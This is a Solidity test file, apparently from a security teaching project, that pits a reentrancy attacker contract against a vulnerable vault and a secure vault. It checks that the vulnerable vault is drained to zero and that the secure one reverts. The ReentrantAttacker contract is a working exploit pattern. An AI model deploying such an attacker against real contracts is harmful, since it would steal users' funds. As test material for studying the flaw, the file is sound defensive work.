// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { VulnerableVault } from "../contracts/vulnerable/VulnerableVault.sol";
import { SecureVault } from "../contracts/secure/SecureVault.sol";

interface Vm {
    function deal(address account, uint256 newBalance) external;
    function prank(address sender) external;
    function expectRevert() external;
}

abstract contract LocalTestBase {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function makeAddr(string memory name) internal pure returns (address) {
        return address(uint160(uint256(keccak256(bytes(name)))));
    }

    function assertEq(uint256 actual, uint256 expected, string memory reason) internal pure {
        require(actual == expected, reason);
    }

    function assertEq(uint256 actual, uint256 expected) internal pure {
        require(actual == expected, "assertEq failed");
    }

    function assertGt(uint256 actual, uint256 expected, string memory reason) internal pure {
        require(actual > expected, reason);
    }
}

contract ReentrantAttacker {
    VulnerableVault private immutable vault;

    constructor(VulnerableVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        require(msg.value > 0, "fund attacker");
        vault.deposit{ value: msg.value }();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}

contract ReentrantAttackerAgainstSecure {
    SecureVault private immutable vault;

    constructor(SecureVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        vault.deposit{ value: msg.value }();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}

contract ReentrancyTest is LocalTestBase {
    VulnerableVault private vulnerable;
    SecureVault private secure;

    address private victim = makeAddr("victim");
    address private attacker = makeAddr("attacker");

    function setUp() public {
        vulnerable = new VulnerableVault();
        secure = new SecureVault();

        vm.deal(victim, 20 ether);
        vm.deal(attacker, 2 ether);

        vm.prank(victim);
        vulnerable.deposit{ value: 10 ether }();

        vm.prank(victim);
        secure.deposit{ value: 10 ether }();
    }

    function test_VulnerableVaultCanBeDrainedByReentrancy() public {
        ReentrantAttacker exploit = new ReentrantAttacker(vulnerable);
        vm.prank(attacker);
        exploit.attack{ value: 1 ether }();

        assertEq(address(vulnerable).balance, 0, "vault should be drained in local fixture");
        assertGt(address(exploit).balance, 1 ether, "attacker should profit beyond initial deposit");
        assertEq(vulnerable.balances(address(exploit)), 0);
    }

    function test_SecureVaultBlocksReentrancy() public {
        ReentrantAttackerAgainstSecure exploit = new ReentrantAttackerAgainstSecure(secure);
        vm.prank(attacker);
        vm.expectRevert();
        exploit.attack{ value: 1 ether }();

        assertEq(address(secure).balance, 10 ether, "failed attack must roll back attacker deposit");
        assertEq(secure.balances(victim), 10 ether, "victim balance must remain intact");
    }
}
